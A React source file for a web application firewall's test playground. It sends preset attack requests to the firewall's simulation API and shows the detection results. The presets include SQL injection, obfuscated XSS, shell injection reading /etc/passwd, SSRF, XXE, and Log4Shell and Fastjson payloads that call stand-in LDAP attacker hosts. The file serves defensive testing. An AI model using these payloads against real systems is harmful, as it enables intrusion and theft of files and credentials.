import { useState } from 'react'
import { Code2, Play, Repeat } from 'lucide-react'
import { toast } from 'sonner'
import type { InspectionDecision } from '@/types/api'
import { api } from '@/lib/api'
import { formatLatencyUs } from '@/lib/format'
import { Badge } from '@/components/ui/badge'
import { Button } from '@/components/ui/button'
import {
  Card,
  CardContent,
  CardDescription,
  CardHeader,
  CardTitle,
} from '@/components/ui/card'
import { Input } from '@/components/ui/input'
import {
  Select,
  SelectContent,
  SelectItem,
  SelectTrigger,
  SelectValue,
} from '@/components/ui/select'
import { Tabs, TabsContent, TabsList, TabsTrigger } from '@/components/ui/tabs'
import { Textarea } from '@/components/ui/textarea'
import { Main } from '@/components/layout/main'
import { WafHeader } from '@/components/layout/waf-header'
import { ActionBadge, LayerBadge, SeverityBadge } from '@/components/waf-badges'

interface PresetDef {
  id: string
  label: string
  method: string
  path: string
  query: string
  body: string
}

const PRESETS: PresetDef[] = [
  {
    id: 'sqli',
    label: 'SQL AST 折叠',
    method: 'GET',
    path: '/api/users',
    query: "id=' OR (3-2)=(5-4)--",
    body: '',
  },
  {
    id: 'xss',
    label: 'JS AST 去混淆',
    method: 'POST',
    path: '/api/comments',
    query: '',
    body: '{"comment":"eval(String.fromCharCode(97,108,101,114,116,40,49,41))"}',
  },
  {
    id: 'rce',
    label: 'RCE (Shell IFS)',
    method: 'GET',
    path: '/api/ping',
    query: 'host=127.0.0.1;cat${IFS}/etc/passwd',
    body: '',
  },
  {
    id: 'ssrf',
    label: 'SSRF (Hex IP)',
    method: 'POST',
    path: '/api/webhook',
    query: '',
    body: '{"callback":"http://0x7f000001:8080/internal/admin"}',
  },
  {
    id: 'log4j',
    label: 'Log4Shell 嵌套',
    method: 'POST',
    path: '/api/login',
    query: '',
    body: '{"user":"${${lower:j}ndi:${::-l}dap://attacker.test/exp}"}',
  },
  {
    id: 'deser',
    label: 'Fastjson @type',
    method: 'POST',
    path: '/api/json',
    query: '',
    body: '{"@type":"com.sun.rowset.JdbcRowSetImpl","dataSourceName":"ldap://evil.test/a"}',
  },
  {
    id: 'xxe',
    label: 'XXE 实体注入',
    method: 'POST',
    path: '/api/xml',
    query: '',
    body: '<!DOCTYPE foo [<!ENTITY xxe SYSTEM "file:///etc/passwd">]><foo>&xxe;</foo>',
  },
  {
    id: 'honeypot',
    label: '蜜罐诱捕 (/.env)',
    method: 'GET',
    path: '/.env',
    query: '',
    body: '',
  },
  {
    id: 'benign',
    label: '正常请求',
    method: 'POST',
    path: '/api/search',
    query: 'page=1',
    body: '{"query":"How to write a high-performance Rust WAF using hyper and tokio?"}',
  },
]

interface MutationStepResult {
  step: number
  payload: string
  decision: InspectionDecision
}

export function PlaygroundFeature({
  embedded = false,
}: {
  embedded?: boolean
}) {
  const [method, setMethod] = useState('POST')
  const [path, setPath] = useState('/api/search')
  const [query, setQuery] = useState('')
  const [clientIp, setClientIp] = useState('198.51.100.77')
  const [body, setBody] = useState('')
  const [running, setRunning] = useState(false)
  const [decision, setDecision] = useState<InspectionDecision | null>(null)
  const [mutationSteps, setMutationSteps] = useState<
    MutationStepResult[] | null
  >(null)

  const executeSim = async (override?: {
    method: string
    path: string
    query: string
    body: string
  }) => {
    setRunning(true)
    setMutationSteps(null)
    try {
      const res = await api.simulate({
        method: override?.method ?? method,
        path: override?.path ?? path,
        query: override?.query ?? query,
        client_ip: clientIp.trim() || '198.51.100.77',
        body: override?.body ?? body,
      })
      setDecision(res)
    } catch (err) {
      toast.error(err instanceof Error ? err.message : '演练执行失败')
    } finally {
      setRunning(false)
    }
  }

  const handleLoadPreset = (p: PresetDef) => {
    setMethod(p.method)
    setPath(p.path)
    setQuery(p.query)
    setBody(p.body)
    executeSim({ method: p.method, path: p.path, query: p.query, body: p.body })
  }

  const handleRunMutationLoop = async () => {
    setRunning(true)
    setDecision(null)
    const ip = `203.0.113.${Math.floor(10 + Math.random() * 200)}`
    setClientIp(ip)
    const variants = [
      "q=' OR 1=1--",
      'q=%27%20UNION%20SELECT%201,2--',
      "q=1'/**/AND/**/SLEEP(5)#",
    ]
    try {
      const results: MutationStepResult[] = []
      for (let i = 0; i < variants.length; i++) {
        const res = await api.simulate({
          method: 'GET',
          path: '/api/search',
          query: variants[i],
          client_ip: ip,
          body: '',
        })
        results.push({ step: i + 1, payload: variants[i], decision: res })
      }
      setMutationSteps(results)
      setDecision(results[results.length - 1].decision)
      toast.success('3x AI 变异闭环演练完成', { description: `来源 IP ${ip}` })
    } catch (err) {
      toast.error(err instanceof Error ? err.message : '演练失败')
    } finally {
      setRunning(false)
    }
  }

  const content = (
    <div className='space-y-4'>
      <div className='flex flex-wrap items-center justify-between gap-2'>
        <div>
          <h2 className='text-base font-semibold tracking-tight'>红蓝演练台</h2>
          <p className='text-xs text-muted-foreground'>
            直连内核检测管线，验证 AST 语义分析、NanoScore 归因与反 AI 变异闭环
          </p>
        </div>
        <Button
          variant='outline'
          size='sm'
          disabled={running}
          onClick={handleRunMutationLoop}
        >
          <Repeat className='size-3.5' />
          一键演练 3x AI 变异闭环
        </Button>
      </div>

      <div className='grid gap-4 xl:grid-cols-12'>
          {/* Left: Request Builder */}
          <Card className='xl:col-span-6'>
            <CardHeader>
              <CardTitle>模拟请求构建</CardTitle>
              <CardDescription>点击预设载荷立即执行检测</CardDescription>
            </CardHeader>
            <CardContent className='space-y-4'>
              <div className='flex flex-wrap gap-1.5'>
                {PRESETS.map((p) => (
                  <Button
                    key={p.id}
                    variant='outline'
                    size='sm'
                    className='h-7 text-xs'
                    disabled={running}
                    onClick={() => handleLoadPreset(p)}
                  >
                    {p.label}
                  </Button>
                ))}
              </div>

              <div className='space-y-3 border-t pt-4'>
                <div className='grid grid-cols-12 gap-2'>
                  <div className='col-span-3'>
                    <Select value={method} onValueChange={setMethod}>
                      <SelectTrigger className='w-full font-mono text-xs'>
                        <SelectValue />
                      </SelectTrigger>
                      <SelectContent>
                        <SelectItem value='GET'>GET</SelectItem>
                        <SelectItem value='POST'>POST</SelectItem>
                        <SelectItem value='PUT'>PUT</SelectItem>
                        <SelectItem value='DELETE'>DELETE</SelectItem>
                      </SelectContent>
                    </Select>
                  </div>
                  <div className='col-span-9'>
                    <Input
                      value={path}
                      onChange={(e) => setPath(e.target.value)}
                      placeholder='/api/search'
                      className='font-mono text-xs'
                    />
                  </div>
                </div>

                <div className='grid grid-cols-12 gap-2'>
                  <div className='col-span-8'>
                    <Input
                      value={query}
                      onChange={(e) => setQuery(e.target.value)}
                      placeholder="Query String（如 id=' OR 1=1--）"
                      className='font-mono text-xs'
                    />
                  </div>
                  <div className='col-span-4'>
                    <Input
                      value={clientIp}
                      onChange={(e) => setClientIp(e.target.value)}
                      placeholder='来源 IP'
                      className='font-mono text-xs'
                    />
                  </div>
                </div>

                <Textarea
                  rows={7}
                  value={body}
                  onChange={(e) => setBody(e.target.value)}
                  placeholder='请求体（JSON / Form / XML / Raw）'
                  className='font-mono text-xs'
                />

                <Button
                  disabled={running}
                  onClick={() => executeSim()}
                  className='w-full'
                >
                  <Play className='size-4' />
                  {running ? '检测中...' : '发送检测'}
                </Button>
              </div>
            </CardContent>
          </Card>

          {/* Right: Structured Decision & Raw JSON */}
          <Card className='xl:col-span-6'>
            <CardHeader>
              <CardTitle>检测结果</CardTitle>
              <CardDescription>AST 追踪、NanoScore 归因与原始响应</CardDescription>
            </CardHeader>
            <CardContent>
              {!decision && !mutationSteps ? (
                <div className='flex h-80 flex-col items-center justify-center gap-2 text-center text-sm text-muted-foreground'>
                  <Code2 className='size-6 opacity-60' />
                  <p>点击左侧预设载荷或发送自定义请求查看检测输出</p>
                </div>
              ) : (
                <Tabs defaultValue='structured' className='space-y-4'>
                  <TabsList>
                    <TabsTrigger value='structured'>结构化剖析</TabsTrigger>
                    <TabsTrigger value='raw'>Raw JSON</TabsTrigger>
                  </TabsList>

                  <TabsContent
                    value='structured'
                    className='max-h-[520px] space-y-4 overflow-y-auto pe-1'
                  >
                    {mutationSteps && (
                      <div className='space-y-2 rounded-lg border bg-muted/30 p-3.5'>
                        <div className='text-xs font-semibold'>
                          3x 连续变异闭环追踪
                        </div>
                        {mutationSteps.map((s) => (
                          <div
                            key={s.step}
                            className='flex flex-wrap items-center justify-between gap-2 rounded-md border bg-card px-3 py-2 text-xs'
                          >
                            <div className='flex min-w-0 items-center gap-2'>
                              <span className='font-mono text-muted-foreground'>
                                #{s.step}
                              </span>
                              <code className='truncate font-mono'>
                                {s.payload}
                              </code>
                            </div>
                            <div className='flex shrink-0 items-center gap-2'>
                              <ActionBadge action={s.decision.action} />
                              <span className='font-mono text-muted-foreground tabular-nums'>
                                AI {s.decision.agent_risk_score}
                              </span>
                            </div>
                          </div>
                        ))}
                      </div>
                    )}

                    {decision && (
                      <>
                        <div className='grid grid-cols-2 divide-y rounded-lg border sm:grid-cols-4 sm:divide-x sm:divide-y-0'>
                          <div className='p-3'>
                            <div className='mb-1 text-xs text-muted-foreground'>
                              处置动作
                            </div>
                            <ActionBadge action={decision.action} />
                          </div>
                          <div className='p-3'>
                            <div className='text-xs text-muted-foreground'>
                              综合分
                            </div>
                            <div className='text-lg font-bold tabular-nums'>
                              {decision.total_score}
                            </div>
                          </div>
                          <div className='p-3'>
                            <div className='text-xs text-muted-foreground'>
                              AI 风险
                            </div>
                            <div className='text-lg font-bold tabular-nums'>
                              {decision.agent_risk_score}
                            </div>
                          </div>
                          <div className='p-3'>
                            <div className='text-xs text-muted-foreground'>
                              检测耗时
                            </div>
                            <div className='text-lg font-bold tabular-nums'>
                              {formatLatencyUs(decision.latency_us)}
                            </div>
                          </div>
                        </div>

                        {decision.nanoscore && (
                          <div className='space-y-2 rounded-lg border p-3.5 text-xs'>
                            <div className='flex items-center justify-between'>
                              <span className='font-semibold'>
                                NanoScore 评分
                              </span>
                              <span className='font-mono font-semibold tabular-nums'>
                                {decision.nanoscore.global_score} / 100
                              </span>
                            </div>
                            <div className='grid grid-cols-4 gap-2 font-mono text-muted-foreground tabular-nums'>
                              <span>SQLi {decision.nanoscore.sqli_score}</span>
                              <span>XSS {decision.nanoscore.xss_score}</span>
                              <span>RCE {decision.nanoscore.rce_score}</span>
                              <span>
                                Evasion {decision.nanoscore.evasion_score}
                              </span>
                            </div>
                            {decision.nanoscore.top_contributors.length > 0 && (
                              <div className='flex flex-wrap gap-1.5 pt-1'>
                                {decision.nanoscore.top_contributors.map(
                                  ([k, v]) => (
                                    <Badge
                                      key={k}
                                      variant='secondary'
                                      className='font-mono'
                                    >
                                      {k}: {v >= 0 ? `+${v}` : v}
                                    </Badge>
                                  )
                                )}
                              </div>
                            )}
                          </div>
                        )}

                        {decision.deception_response && (
                          <div className='space-y-1 rounded-lg border bg-muted/40 p-3.5 text-xs'>
                            <div className='font-semibold'>
                              命中陷阱：{decision.deception_response.trap_id} (
                              {decision.deception_response.trap_action})
                            </div>
                            <div className='font-mono text-muted-foreground'>
                              HTTP {decision.deception_response.status} · Tarpit{' '}
                              {decision.deception_response.tarpit_ms}ms ·{' '}
                              {decision.deception_response.matched_summary}
                            </div>
                          </div>
                        )}

                        <div className='space-y-2'>
                          <div className='text-xs font-semibold'>
                            规则命中明细 ({decision.findings.length})
                          </div>
                          {decision.findings.length === 0 ? (
                            <div className='rounded-lg border p-3.5 text-xs text-muted-foreground'>
                              请求未触发攻击特征，已正常放行。
                            </div>
                          ) : (
                            decision.findings.map((f, idx) => (
                              <div
                                key={`${f.rule_id}-${idx}`}
                                className='space-y-1.5 rounded-lg border p-3 text-xs'
                              >
                                <div className='flex flex-wrap items-center justify-between gap-2'>
                                  <div className='flex flex-wrap items-center gap-1.5'>
                                    <LayerBadge layer={f.layer} />
                                    <SeverityBadge severity={f.severity} />
                                    <span className='font-mono font-semibold'>
                                      {f.rule_id}
                                    </span>
                                    <span className='font-mono text-muted-foreground'>
                                      @ {f.location}
                                    </span>
                                  </div>
                                  <Badge
                                    variant='secondary'
                                    className='font-mono tabular-nums'
                                  >
                                    +{f.score}
                                  </Badge>
                                </div>
                                <p className='text-foreground/90'>
                                  {f.explanation}
                                </p>
                                {f.token_trace && (
                                  <div className='rounded border bg-muted/50 px-2.5 py-1 font-mono text-muted-foreground break-all'>
                                    AST: {f.token_trace}
                                  </div>
                                )}
                              </div>
                            ))
                          )}
                        </div>
                      </>
                    )}
                  </TabsContent>

                  <TabsContent value='raw'>
                    <pre className='max-h-[520px] overflow-auto rounded-md border bg-muted/50 p-3.5 font-mono text-xs whitespace-pre-wrap'>
                      {JSON.stringify(mutationSteps ?? decision, null, 2)}
                    </pre>
                  </TabsContent>
                </Tabs>
              )}
            </CardContent>
          </Card>
        </div>
    </div>
  )

  if (embedded) return content

  return (
    <>
      <WafHeader />
      <Main>{content}</Main>
    </>
  )
}
